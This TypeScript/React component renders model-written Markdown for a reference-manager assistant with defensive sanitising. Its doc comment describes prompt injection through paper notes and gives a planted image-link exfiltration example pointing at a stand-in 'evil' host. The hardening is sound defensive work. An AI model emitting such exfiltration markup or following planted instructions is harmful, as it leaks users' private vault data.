import { isValidElement, useMemo, type ReactNode } from 'react';
import ReactMarkdown, { defaultUrlTransform } from 'react-markdown';
import remarkGfm from 'remark-gfm';
import rehypeHighlight from 'rehype-highlight';
import bash from 'highlight.js/lib/languages/bash';
import javascript from 'highlight.js/lib/languages/javascript';
import json from 'highlight.js/lib/languages/json';
import latex from 'highlight.js/lib/languages/latex';
import python from 'highlight.js/lib/languages/python';
import r from 'highlight.js/lib/languages/r';
import sql from 'highlight.js/lib/languages/sql';
import typescript from 'highlight.js/lib/languages/typescript';
import { getValidHttpUrl } from '@/lib/safeUrl';
import { replaceCiteIdsInLatexBlocks } from '@/lib/bibbiCiteKeys';
import { CodeBlock } from './CodeBlock';

/** The languages bibbi's code blocks highlight; any other block shows as plain text. */
const HIGHLIGHT = {
  languages: { bash, javascript, json, latex, python, r, sql, typescript },
  aliases: { bash: ['sh', 'shell'], javascript: ['js'], latex: ['tex'], python: ['py'], typescript: ['ts'] },
  detect: false,
  plainText: ['bibtex', 'text', 'txt'],
};

const languageOf = (children: ReactNode): string | null => {
  const child = Array.isArray(children) ? children[0] : children;
  if (!isValidElement<{ className?: string }>(child)) return null;
  return /language-([\w+-]+)/.exec(child.props.className ?? '')?.[1] ?? null;
};

const CITATION = /\[\[item:([0-9a-zA-Z-]+)(?:\|([^\]]{1,40}))?\]\]/g;

/**
 * bibbi's answer as Markdown (refhub-io/refhub.io#447), made safe for text a model wrote after
 * reading paper notes and abstracts other tools put in front of it:
 * - no raw HTML, and no images: an image renders as its alt text, so a planted
 *   ![](https://evil/?q=…) can't send vault text anywhere;
 * - links only for http(s) URLs, opened on click, with noopener noreferrer nofollow;
 * - [[item:<id>]] citations go to renderCitation. They're marked with a scheme carrying a random
 *   token per render, so a link the model writes itself can never pose as one.
 */
export function BibbiMarkdown({ text, renderCitation, bibkeyFor }: {
  text: string;
  renderCitation: (itemId: string, where?: string) => ReactNode;
  /** A paper id's bibkey: a \cite{<id>} in a latex block shows (and copies) as the bibkey. */
  bibkeyFor?: (itemId: string) => string | undefined;
}) {
  const citeScheme = useMemo(() => `bibbicite${Math.random().toString(36).slice(2, 12)}:`, []);
  const source = bibkeyFor ? replaceCiteIdsInLatexBlocks(text, bibkeyFor) : text;
  const withCitations = source.replace(CITATION, (_m, id: string, where?: string) => `[cite](${citeScheme}${id}${where ? `?${encodeURIComponent(where)}` : ''})`);
  return (
    <div className="prose prose-sm max-w-none dark:prose-invert prose-p:my-2 prose-ul:my-2 prose-ol:my-2 prose-pre:my-2">
      <ReactMarkdown
        remarkPlugins={[remarkGfm]}
        rehypePlugins={[[rehypeHighlight, HIGHLIGHT]]}
        urlTransform={(url) => (url.startsWith(citeScheme) ? url : defaultUrlTransform(url))}
        components={{
          pre: ({ children }) => <CodeBlock language={languageOf(children)}>{children}</CodeBlock>,
          img: ({ alt }) => <span className="text-muted-foreground">[{alt || 'image'}]</span>,
          a: ({ href, children }) => {
            if (href?.startsWith(citeScheme)) {
              const [id, where] = href.slice(citeScheme.length).split('?');
              let place: string | undefined;
              try { place = where ? decodeURIComponent(where) : undefined; } catch { place = undefined; }
              return <>{renderCitation(id, place)}</>;
            }
            const safe = getValidHttpUrl(href);
            if (!safe) return <span>{children}</span>;
            return <a href={safe} target="_blank" rel="noopener noreferrer nofollow">{children}</a>;
          },
        }}
      >
        {withCitations}
      </ReactMarkdown>
    </div>
  );
}
